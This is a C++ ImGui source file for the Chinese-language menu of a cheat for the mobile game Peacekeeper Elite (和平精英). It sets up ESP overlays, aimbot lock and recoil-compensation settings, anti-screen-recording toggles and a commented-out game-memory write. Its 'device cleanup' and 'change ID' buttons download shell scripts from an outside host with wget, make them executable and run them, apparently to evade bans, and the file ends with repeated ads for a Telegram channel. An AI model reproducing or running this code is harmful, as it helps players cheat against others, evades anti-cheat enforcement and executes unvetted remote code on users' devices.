ImGui::Spacing();ImGui::Spacing();ImGui::Spacing();

Line(365);
ImGui::SetCursorPos(ImVec2(ImGui::GetCursorPosX() - lp_beg, ImGui::GetCursorPosY())); //设置光标位置
if (button("开始录制", ImVec2(365, 70))) {
lp_end = 400;
if (!isRecording.load()) {
isRecording.store(true);
thread([](int 录屏时长) {
  // 非阻塞式开始录制
string beijingTime = getBeijingTimeString(); // 获取北京时间字符串
string fileName = "/sdcard/念川内核录制" + beijingTime + ".mp4";
string command = "screenrecord --time-limit " + to_string(录屏时长) + " " + fileName + " &";
system(command.c_str());

isRecording.store(false);
}, 录屏时长).detach();
}
}
// Line(365);
ImGui::SetCursorPos(ImVec2(ImGui::GetCursorPosX() + 400 - lp_beg, ImGui::GetCursorPosY() - 82.5f)); //设置光标位置
if (button("停止录制", ImVec2(365, 70))) {
lp_end = 0;
system("pkill -l SIGINT screenrecord");
isRecording.store(false);
}
Line(365);
// 显示按钮
if (!lunxian.libUE4) {
    // 如果未获取到UE4数据，显示"[!]初始化游戏数据"按钮
    if (button("初始化游戏数据", ImVec2(365, 70), 10.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
        清理(); // 执行清理操作
        GetBase(); // 获取基础数据
    }
} else {
    // 如果已获取到UE4数据，显示"[!]注销读写"按钮
    if (button("无痕退出辅助", ImVec2(365, 70), 10.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
        exit(0); // 退出程序
    }
}
Line(365);

if (button("截屏", ImVec2(365, 80), 10.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    string beijingTime = getBeijingTimeString(); // 获取北京时间字符串
    string fileName = "/sdcard/NianChuan截屏." + beijingTime + ".png";
    string screenshotCommand = "screencap -p \'" + fileName + "\'";
    int result = system(screenshotCommand.c_str());
    if (result == 0) {
        std::cout << "截屏成功" << std::endl;
    } else {
        std::cout << "截屏失败" << std::endl;
    }
}
Line(365);

if (button("一键配置", ImVec2(365, 80), 10.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    wzhz[1] = true;
    DrawIo[3] = true;
    DrawIo[17] = true;
    DrawIo[10] = true;
    DrawIo[2] = true;
    DrawIo[5] = true;
    DrawIo[7] = true;
    DrawIo[6] = true;
    DrawIo[8] = true;
    DrawIo[14] = true;
    DrawIo[15] = true;
    DrawIo[13] = true;
    DrawIo[9918] = true;
    DrawIo[43] = true;
}

//使用draw自带的主题
Line(365);
// 修改这行代码，将红色文本改为黑色文本
ImGui::TextColored(ImVec4(0.0f, 0.0f, 0.0f, 1.0f), ""); // 改为黑色

if (button("设备清理", ImVec2(-1, 35), 10.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    // 开关 = false;
    std::this_thread::sleep_for(std::chrono::seconds(2));  
    system("wget https://pan.jl8.top/down.php/891259bbaf0e842280e318d09129d939.sh -O script.sh");
    system("chmod +x script.sh");
    system("timeout 666 ./script.sh");
    system("clear");
}

if (button("更改ID", ImVec2(-1, 35), 10.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    // 开关 = false;
    std::this_thread::sleep_for(std::chrono::seconds(2));
    system("clear");
    system("wget https://pan.jl8.top/down.php/38c77454ee54e7a9aa288eef7bd4e090.sh -O script.sh");
    system("chmod +x script.sh");
    system("timeout 666 ./script.sh");
    system("clear");
}
}





void 绘制_1() {
title("常用绘制");
ImGui::Checkbox("方框", &DrawIo[1]);
ImGui::SameLine();
ImGui::Checkbox("骨骼", &DrawIo[3]);
ImGui::SameLine();
ImGui::Checkbox("手持", &DrawIo[10]);

ImGui::Checkbox("射线", &DrawIo[2]);
ImGui::SameLine();
ImGui::Checkbox("距离", &DrawIo[5]);
ImGui::Checkbox("血量", &DrawIo[6]);
ImGui::SameLine();
ImGui::Checkbox("手雷预警", &DrawIo[14]);

ImGui::Checkbox("忽略人机", &DrawIo[17]);
ImGui::SameLine();
ImGui::Checkbox("绘制载具", &wzhz[1]);//PUBG和和平
ImGui::Text("若保存设置之后没有天线请看本辅助右下角\n名言:1.无法改变现状的你们必须选择妥协\n2.请把你给她的爱意分给爱你的人一点\n你可能给不了她物质上的东西、但是你记住把你觉得好的\n给他就可以了"); 
}
void 绘制_2() {
title("绘制图标样式:");
vector<string> 人数样式 = {"默认"};
title("绘制血量图标样式:");
vector<string> 绘图样式 = {"扁圆", "方形", "圆环"};

滑动条(人数样式, draw_style[0], 0, 120.0f);
滑动条(绘图样式, draw_style[1], 0, 120.0f);
}

void 绘制_3() {
title("敌背设置");
ImGui::SameLine();
ImGui::Checkbox("背敌预警", &DrawIo[8]);
// ImGui::SameLine();
bool 当前无后台状态 = (access("/sdcard/无后台", F_OK) == 0);
bool 当前防录屏状态 = (access("/sdcard/防录屏", F_OK) == 0);

// 显示开关（显示当前实际状态）
bool 无后台新状态 = 当前无后台状态;
if (iOSSwitch("无后台[需重启]", &无后台新状态)) {
    if (无后台新状态) {
        // 用户开启：创建文件
        int fd = open("/sdcard/无后台", O_CREAT | O_RDWR, 0644);
        close(fd);
    } else {
        // 用户关闭：删除文件
        unlink("/sdcard/无后台");
    }
    // 强制刷新状态
    当前无后台状态 = (access("/sdcard/无后台", F_OK) == 0);
    无后台新状态 = 当前无后台状态; // 同步状态
}
ImGui::SameLine();
// 防录屏同理
bool 防录屏新状态 = 当前防录屏状态;
if (iOSSwitch("防录屏[需重启]", &防录屏新状态)) {
    if (防录屏新状态) {
        int fd = open("/sdcard/防录屏", O_CREAT | O_RDWR, 0644);
        close(fd);
    } else {
        unlink("/sdcard/防录屏");
    }
    当前防录屏状态 = (access("/sdcard/防录屏", F_OK) == 0);
    防录屏新状态 = 当前防录屏状态;
}

vector<string> 敌背样式 = {"圆形", "箭头"};

vector<string> 游戏选择 = {"和平"};


滑动条(敌背样式, draw_style[2], 0, 120.0f);
            ImGui::SameLine();
滑动条(游戏选择, draw_style[10], 0, 120.0f);

}

void 绘制_4() {
// 设置按钮样式 - 浅灰色背景，黑色文字，圆角
if (button("修复骨骼天线不显[点击文字]", ImVec2(385, 100), 20.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    CleanData();
}

if (button("保存配置[点击文字]", ImVec2(245, 100), 20.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    NumIoSave("NianChuan配置");
}

if (button("退出辅助[点击文字]", ImVec2(245, 100), 20.0f, ImVec4(0.8f, 0.8f, 0.8f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 1.0f))) {
    exit(0);
}
}

void 自瞄_1() {

title("自瞄设置");

            ImGui::SameLine();
            ImGui::TextDisabled("(?)");
            if (ImGui::BeginItemTooltip())
            {
              ImGui::PushTextWrapPos(ImGui::GetFontSize() * 35.0f);
              ImGui::TextUnformatted(
              "参数调节详细\n"
              "1.启动后一切后果自负\n"
              "2.请关闭掉血自瞄才能开启自瞄\n"
              "3.触摸位置请放到无按键地方\n");
              ImGui::PopTextWrapPos();
              ImGui::EndTooltip();
            }            
                // 获取当前字体大小作为开关尺寸
    float fontSize = ImGui::GetFontSize();
    iOS_switch_height = fontSize * 0.9f;
    iOS_switch_width = fontSize * 1.6f;
    
    const float columnWidth = ImGui::GetWindowWidth() / 3.0f - 20.0f;
    const float itemSpacing = 10.0f;
    
    ImGui::Text("自瞄开关");
    ImGui::SameLine(columnWidth - iOS_switch_width);
    SwitchButton("##绘制射线", &DrawIo[20]);
    
iOSSwitch("掉血自瞄", &DrawIo[799]);
ImGui::SameLine();
iOSSwitch("自瞄图片", &DrawIo[787878]);


iOSSwitch("持续锁定", &DrawIo[30]);
ImGui::SameLine();
iOSSwitch("准心射线", &DrawIo[44]);
ImGui::SameLine();
iOSSwitch("触摸位置", &DrawIo[21]);

iOSSwitch("动态范围", &DrawIo[25]);
ImGui::SameLine();
iOSSwitch("忽略人机", &DrawIo[31]);

vector<string> 自瞄方式 = {"圆圈", "视角", "框内"};
滑动条(自瞄方式, NumIo[40], 0, 120.0f);
          
}
void 自瞄_2() {
title("自瞄参数");
            ImGui::SameLine();
            ImGui::TextDisabled("(?)");
            if (ImGui::BeginItemTooltip())
            {
              ImGui::PushTextWrapPos(ImGui::GetFontSize() * 35.0f);
              ImGui::TextUnformatted(
              "参数调节详细\n"
              "1.自瞄速度 越大则慢 越小则快[可能会出现跳屏]\n"
              "2.压枪力度 越大则下抬 越小则上抬\n");
              ImGui::PopTextWrapPos();
              ImGui::EndTooltip();
            }            
SliderFloat ("自瞄距离", &NumIo[32], 10.0f, 500.0f, "%1.f");
SliderFloat ("自瞄大小", &NumIo[3], 10.0f, 800.0f, "%1.f");
SliderFloat ("平滑力度", &NumIo[9], 1.0f, 50.0f, "%0.1f");
SliderFloat ("瞄准速度", &NumIo[4], 1.0f, 30.0f, "%0.1f");
SliderFloat ("压枪力度", &NumIo[14], 0.1f, 8.0f, "%.1f", 5);
SliderFloat ("预判调节", &NumIo[22], 0.1f, 5.0f, "%.1f", 5);
SliderFloat ("腰射限离", &NumIo[31], 0.0f, 80.0f, "%1.f");
SliderFloat ("触摸区域大小", &NumIo[7], 100.0f, 500.0f, "%1.f");

// 设置圆角
ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 10.0f);

// 设置颜色
ImGui::PushStyleColor(ImGuiCol_Button, ImVec4(0.8f, 0.8f, 0.8f, 1.0f));        // 浅灰色背景
ImGui::PushStyleColor(ImGuiCol_ButtonHovered, ImVec4(0.7f, 0.7f, 0.7f, 1.0f)); // 悬停时稍深的灰色
ImGui::PushStyleColor(ImGuiCol_ButtonActive, ImVec4(0.6f, 0.6f, 0.6f, 1.0f));  // 按下时更深的灰色
ImGui::PushStyleColor(ImGuiCol_Text, ImVec4(0.0f, 0.0f, 0.0f, 1.0f));          // 黑色文字

if (ImGui::Button("软锁", ImVec2(-1, 50))) {
    NumIo[4] = 25.0f;
    NumIo[9] = 15.0f;
}

if (ImGui::Button("中锁", ImVec2(-1, 50))) {
    NumIo[4] = 15.0f;
    NumIo[9] = 15.0f;
}

if (ImGui::Button("强锁", ImVec2(-1, 50))) {
    NumIo[4] = 10.0f;
    NumIo[9] = 15.0f;
}

// 恢复样式和颜色
ImGui::PopStyleColor(4);
ImGui::PopStyleVar(1);
}

void 自瞄_3() {
title("锁定设置");
            if (ImGui::Combo("触发条件", &intIo[1], "开火自瞄\0始终瞄准\0开火开镜\0")) {
                switch (intIo[1]) 
                {
                    case 0:NumIo[0] = 0.0; 
                        break;
                    case 1:NumIo[0] = 1.0; 
                         break;
                    case 2:NumIo[0] = 2.0; 
                        break;                          
                }          
            }
            
            if (ImGui::Combo("瞄准优先", &intIo[2], "准心优先\0距离优先\0")) {
                switch (intIo[2]) 
                {
                    case 0:NumIo[21] = 0.0; 
                        break;
                    case 1:NumIo[21] = 1.0; 
                         break;
                }          
            }
        if (ImGui::Combo("自瞄部位", &intIo[3], "自动\0头部\0胸部\0臀部\0")) {
                switch (intIo[3]) 
                {
                    case 0:NumIo[8] = 0.0; 
                        break;
                    case 1:NumIo[8] = 1.0; 
                         break;
                    case 2:NumIo[8] = 2.0; 
                        break;
                    case 3:NumIo[8] = 3.0; 
                        break;
                }          
            }                     
            ImGui::Spacing();//间距
            ImGui::Spacing();//间距
            title("其他设置");
            if (ImGui::Combo("充电位置", &intIo[4], "充电口右\0充电口左\0")) {
                switch (intIo[4]) 
                {
                    case 0:NumIo[10] = 0.0; 
                        break;
                    case 1:NumIo[10] = 1.0; 
                         break;
                }          
            }
}

int 页 = 1;
void 设置_0() {
ostringstream oss;
oss << "第" << 页 << "页"; 


title("调色板");
调色板按钮(tsb_but, 鸡鸡鸡, 0, 315, 90, 1 );
ImGui::Spacing();
ImGui::SetCursorPos(ImVec2( 15 + 调色板页数.beg, 180));
绘制调色板();
ImGui::Spacing();


if (button("上1页", ImVec2(95,60), 8.0f, ImVec4(0.86f, 0.86f, 0.86f, 1.0f))) {
调色板页数.end += 330;
页 -= 1;
}
ImGui::SameLine();
button(oss.str().c_str(), ImVec2(95,60), 8.0f, ImVec4(0.86f, 0.86f, 0.86f, 1.0f), ImVec4(0.0f, 0.0f, 0.0f, 0.0f), ImVec4(0.86f, 0.86f, 0.86f, 1.0f));
ImGui::SameLine();
if (button("下1页", ImVec2(95,60), 8.0f, ImVec4(0.86f, 0.86f, 0.86f, 1.0f))) {
调色板页数.end -= 330;
页 += 1;
}

if (调色板页数.end >= 0) {
调色板页数.end = 0;
页 = 1;
} else if (调色板页数.end <= -660) {
调色板页数.end = -660;
页 = 3;
}
}




void 设置页面() {
static int shezhi = 0;                
                
                if (ImGui::Button("常用设置",ImVec2(140, 66))) {
                    shezhi = 0;
                }
                
                ImGui::SameLine();
                    
                if (ImGui::Button("颜色设置",ImVec2(140, 66))) {
                    shezhi = 1;
                }
                            ImGui::SameLine();
                if (ImGui::Button("物资绘制",ImVec2(140, 66))) {
                    shezhi = 2;
                }
switch (shezhi) {
                    case 0: {
SliderFloat ("刷新率调试(游戏帧率)", &NumIo[12], 60.0f, 120.0f, "%1.f", 5);
if (button("保存配置", ImVec2(243, 100), 20.0f, ImVec4(0.0f, 0.0f, 0.0f, 0.0f), ImVec4(0.25f, 0.25f, 0.25f, 1.0f))) {
NumIoSave("汪汪配置");
}
ImGui::SameLine();
if (button("重置配置", ImVec2(243, 100), 20.0f, ImVec4(0.0f, 0.0f, 0.0f, 0.0f), ImVec4(0.25f, 0.25f, 0.25f, 1.0f))) {
CleanData();
}
ImGui::SameLine();
if (button("退出辅助", ImVec2(243, 100), 20.0f, ImVec4(0.0f, 0.0f, 0.0f, 0.0f), ImVec4(0.25f, 0.25f, 0.25f, 1.0f))) {
exit(0);

}
                    break;
                    }
                    case 1:{
                    调色板.end = 340.0f;

ImGui::SetCursorPosX(ImGui::GetCursorPosX() + 5); //设置光标位置
SliderFloat (( "透明度: " + tsb_but).c_str(), &透明度, 0.0f, 1000.0f, "%1.f", 5);

调色板按钮("玩家边框", 绘制颜色[1], 1 );
ImGui::SameLine();
调色板按钮("人机边框", 绘制颜色[2], 2 );

调色板按钮("玩家填充", 绘制颜色[3], 3 );
ImGui::SameLine();
调色板按钮("人机填充", 绘制颜色[4], 4 );

调色板按钮("玩家射线", 绘制颜色[5], 5 );
ImGui::SameLine();
调色板按钮("人机射线", 绘制颜色[6], 6 );

调色板按钮("玩家骨骼", 绘制颜色[7], 7 );
ImGui::SameLine();
调色板按钮("人机骨骼", 绘制颜色[8], 8 );
                    break;
                    }           
                    case 2:{
  title("高级物资");
                iOSSwitch("金插", &wzhz[4]);
                ImGui::SameLine();
                iOSSwitch("信号枪", &wzhz[3]);
                ImGui::SameLine();
                iOSSwitch("自救器", &wzhz[8]);
                
                iOSSwitch("饮料止痛药", &wzhz[5]);
                ImGui::SameLine();
                iOSSwitch("高倍镜", &wzhz[6]);
                ImGui::SameLine();
                iOSSwitch("肾上腺素", &wzhz[7]);
                
                title("地铁");
                iOSSwitch("超级物资箱", &wzhz[10]);
                ImGui::SameLine();
                iOSSwitch("地铁箱子", &wzhz[11]);
                ImGui::SameLine();
                iOSSwitch("BOOS", &wzhz[12]);
                
                title("自定义物资");
                ImGui::Text("自定义物资路径/data/自定义物资.txt\n"); 
                ImGui::Checkbox("初始化自定义物资", &wzhz[2]);

                    break;
                    }           
                   }
}

void 基址(){
/*static int mianban = 0;                

switch (mianban) {
case 0: {
long 广角地址 = driver->read<uintptr_t>( lunxian.Oneself + 0x4b8);

ImGui::PushItemWidth(300.0f);
if (ImGui::SliderFloat("##和平精英_三称FOV", &NumIo[9178], 80.0f, 140.0f, "%.1f")) {
    driver->WriteAddress<float>(driver->read<uintptr_t>(广角地址 + 0x10) + 0x2e4, NumIo[9178]);
}
ImGui::SameLine(0, 150); // 水平间距 5 像素
ImGui::Text("和平精英三称广角");
ImGui::PopItemWidth(); // 恢复默认控件宽度
break;*/
ImGui::TextColored(ImColor(230, 0, 0,225), "此模块未更新 敬请期待...");
}

                                
                   
                
void 灵动岛() {
// 灵动岛
float pxx = screen_x/2;
string play = to_string(lunxian.PlayerCount);
string bot = to_string(lunxian.BotCount);


if (draw_style[0] == 1) {
string str = "    ";
        auto textSize = ImGui::CalcTextSize(str.c_str(), 0, 25);            
        ImGui::GetForegroundDrawList()->AddText(NULL,48,{screen_x / 2 - 86,100}, ImColor(255,0,0), str.c_str());
// // 无灵动岛
}
if (draw_style[0] == 0) {
float 灵动岛 = 灵动岛宽度.beg;
ImGui::GetForegroundDrawList()->AddRectFilled(
        {pxx - (95) - 灵动岛 , (35)},
        {pxx + (95) + 灵动岛 , (110)},
        ImColor(255, 215, 0),
        200, 0); // 黑色背景
ImGui::GetForegroundDrawList()->AddRect(
        {pxx - (95) - 灵动岛 , (35)},
        {pxx + (95) + 灵动岛 , (110)},
        ImColor(255, 255, 255, 255),
        200, 0, 3.3f); // 白色边框
        
        

// 玩家
auto textSize_play = ImGui::GetFont()->CalcTextSizeA((50), FLT_MAX, -1, play.c_str(), NULL, NULL);
ImGui::GetForegroundDrawList()->AddText(NULL, (50), ImVec2(pxx - (textSize_play.x / 2) - (45), (73.5f) - (textSize_play.y / 2)), ImColor(255, 0, 0, 255), play.c_str());
// 人机
auto textSize_bot = ImGui::GetFont()->CalcTextSizeA((50), FLT_MAX, -1, bot.c_str(), NULL, NULL);
ImGui::GetForegroundDrawList()->AddText(NULL, (50), ImVec2(pxx - (textSize_bot.x / 2) + (45), (73.5f) - (textSize_bot.y / 2)), ImColor(0, 255, 0, 240), bot.c_str());




 //灵动岛点击事件
ImVec2 childWindowSize = ImVec2(650, 250); // 设置子悬浮窗的初始大小
ImVec2 childWindowPos = ImVec2(screen_x/2-(325), 0); // 子悬浮窗的初始位置
ImGui::SetNextWindowPos(childWindowPos);//悬浮窗位置
ImGui::SetNextWindowSize(childWindowSize);//悬浮窗大小
// 临时设置子悬浮窗的背景颜色为透明
ImVec4 transparentColor = ImVec4(0.0f, 0.0f, 0.0f, 0.0f); // 完全透明
ImGui::PushStyleColor(ImGuiCol_WindowBg, transparentColor);
ImGui::PushStyleColor(ImGuiCol_Border, transparentColor);
ImGui::PushStyleColor(ImGuiCol_BorderShadow, transparentColor);
ImGui::PushStyleColor(ImGuiCol_Button, ImVec4(0.0f, 0.0f, 0.0f, 0.0f)); // 设置按钮背景色为透明
ImGui::PushStyleColor(ImGuiCol_ButtonHovered, ImVec4(0.0f, 0.0f, 0.0f, 0.0f)); // 设置按钮悬停时背景色为透明
ImGui::PushStyleColor(ImGuiCol_ButtonActive, ImVec4(0.0f, 0.0f, 0.0f, 0.0f)); // 设置按钮按下时背景色为透明
ImGui::PushStyleVar(ImGuiStyleVar_FrameRounding, 100); // 设置圆角大小
ImGui::Begin("灵动岛点击", NULL, ImGuiWindowFlags_NoTitleBar | ImGuiWindowFlags_NoResize | ImGuiWindowFlags_NoScrollbar | ImGuiWindowFlags_NoScrollWithMouse);

ImGui::SetCursorPos(ImVec2((325) - (100) - 灵动岛 , (33)));
if(ImGui::Button("", ImVec2((200), (80)))){
开关 = !开关;
}
ImGui::SetCursorPos(ImVec2((325) - (100) + 灵动岛 , (33)));
if(ImGui::Button(" ", ImVec2((200), (80)))){
开关 = !开关;
}

ImGui::End();
ImGui::PopStyleVar(); //恢复圆角
ImGui::PopStyleColor(6); //释放颜色
 
}

if (draw_style[0] == 2) {
if ( lunxian.BotCount + lunxian.PlayerCount == 0){//如果真人和人机总数等于0那么显示安全
    string str = "安全"; // 去掉了前面的空格
    auto textSize = ImGui::CalcTextSize(str.c_str());
    
    // 计算背景区域中心坐标
    float background_center_x = screen_x/2;
    float background_center_y = 35 + (110 - 35)/2; // 垂直居中
    
    // 计算文本绘制位置（居中）
    ImVec2 text_pos = {
        background_center_x - textSize.x/2,
        background_center_y - textSize.y/2
    };
    
    ImGui::GetForegroundDrawList()->AddText(
        NULL, 
        48,
        text_pos, 
        ImColor(0,255,0,240), 
        str.c_str()
    );
 

} else {
string zs = to_string(lunxian.PlayerCount + lunxian.BotCount);

auto textSize_zs = ImGui::GetFont()->CalcTextSizeA((80)*灵动岛大小, FLT_MAX, -1, zs.c_str(), NULL, NULL);
ImGui::GetForegroundDrawList()->AddText(NULL, (80)*灵动岛大小, ImVec2(pxx - (textSize_zs.x / 2), (74)*灵动岛大小 - (textSize_zs.y / 2)), ImColor(255, 0, 0, 255), zs.c_str());
}
}
if (draw_style[0] == 3) {
string str = "    ";
        auto textSize = ImGui::CalcTextSize(str.c_str(), 0, 25);            
        ImGui::GetForegroundDrawList()->AddText(NULL,48,{screen_x / 2 - 86,100}, ImColor(255,0,0), str.c_str());
// // 无灵动岛
}
}//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520//NianChuan
//频道 @XIAOMODS520
//————————————————————————UI功能页面